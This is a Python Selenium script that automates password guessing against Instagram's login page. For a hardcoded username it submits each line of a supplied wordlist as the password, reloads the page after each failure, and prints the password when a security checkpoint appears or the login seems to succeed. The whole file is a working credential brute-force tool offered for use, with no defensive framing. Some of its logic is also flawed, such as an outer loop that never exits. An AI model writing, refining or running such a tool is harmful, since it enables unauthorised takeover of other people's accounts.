
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.chrome.service import Service
from webdriver_manager.chrome import ChromeDriverManager
import time
import random
# ---------- Setup ----------
filename = __import__("sys").argv[1]
file = open(filename ,"r")
options = webdriver.ChromeOptions()
options.add_argument("--no-sandbox")
options.add_argument("--disable-dev-shm-usage")
options.add_argument("--window-size=1280,800")

driver = webdriver.Chrome(
    service=Service(ChromeDriverManager().install()),
    options=options
)

# ---------- Open page ----------
driver.get("https://www.instagram.com/accounts/login/")

# give it a moment to render JS
time.sleep(4)

# ---------- Extract inputs ----------
inputs = driver.find_elements(By.TAG_NAME, "input")
for i, inp in enumerate(inputs, 1):
    print(f"\nInput #{i}")

    print("name:", inp.get_attribute("name"))
    print("type:", inp.get_attribute("type"))
    print("placeholder:", inp.get_attribute("placeholder"))
p=""
username_input=""
password_input = ""

while True:

   if i >=3:

        for p in file.readlines():
                username_input = driver.find_element(By.NAME, "email")
                password_input = driver.find_element(By.NAME, "pass")

                        # slow typing so you can SEE it happen

                username_input.send_keys("lm6")
                time.sleep(0.1)
                password_input.send_keys(p)
                time.sleep(0.1)

                time.sleep(1)
                try:
                    password_input.send_keys(Keys.RETURN)
                    print("submitting the form")
                except:

                    print("error...retrying")

            # ---------- Wait and watch ----------
                time.sleep(6)

            # ---------- Check result ----------
                print("Current URL:", driver.current_url)

                if "challenge" in driver.current_url:
                   print("⚠️ Verification / checkpoint required")
                   print(f"[+] Password : {p}")
                   break
                elif "login" in driver.current_url:
                   print("❌ Login failed")
                   driver.refresh()
                   print("[+] refreshing the browser...")
                   driver.get("https://www.instagram.com/accounts/login/")
                   time.sleep(4)
                   inputs = driver.find_elements(By.TAG_NAME, "input")
                   for i, inp in enumerate(inputs, 1):
                       print(f"\nInput #{i}")

                       print("name:", inp.get_attribute("name"))
                       print("type:", inp.get_attribute("type"))
                       print("placeholder:", inp.get_attribute("placeholder"))




                else:
                      print("✅ Login likely successful")
                      print(f"[+] Password : {p}")
                      break
   else:
        print("[+] Page loading issues")


driver.quit()
